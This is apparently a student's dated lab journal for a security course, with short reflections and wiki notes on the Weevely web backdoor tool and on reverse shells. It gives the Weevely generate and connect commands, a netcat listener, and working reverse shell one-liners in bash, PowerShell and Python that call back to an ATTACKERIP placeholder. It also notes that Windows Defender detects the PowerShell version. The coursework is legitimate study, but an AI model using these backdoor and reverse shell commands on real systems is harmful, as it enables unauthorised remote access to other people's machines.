# 10/24/21

# Reflections

## Weevely 
* Overall extremely simple program yet very useful
* Nothing tripped me up

## Reverse Shell
* Very interesting and certainly useful
* Powershell command seems not that useful considering windows defender picks up on it, however it is a good start
* Nothing specifically gave me any trouble

# Added to [Weevely](https://github.com/Michael-Pinelli/SEC-335/wiki/Weevely)
## Weevely

### Create a backdoor
* Use the following command to create the file using weevely ```weevely generate password path```

### Connect to backdoor
* Use the following command to connect once the file is in place ```weevely URL password```

# Added to [Reverse Shell](https://github.com/Michael-Pinelli/SEC-335/wiki/Reverse-Shell)
## Reverse Shell

### Opening a listen port
* Open up a listening port on the machine you want to be the host ```nc -nlv -p port```

### Connect to the port
* There are many ways to do this.
* On a linux machine use ```bin/bash -i >& /dev/tcp/ATTACKERIP/ATTACKERPORT 0>&1``` on the target
* On windows if there is no anti virus use ```powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"```
* You can also use a python one liner such as ```python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKERIP",ATTACKERPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'```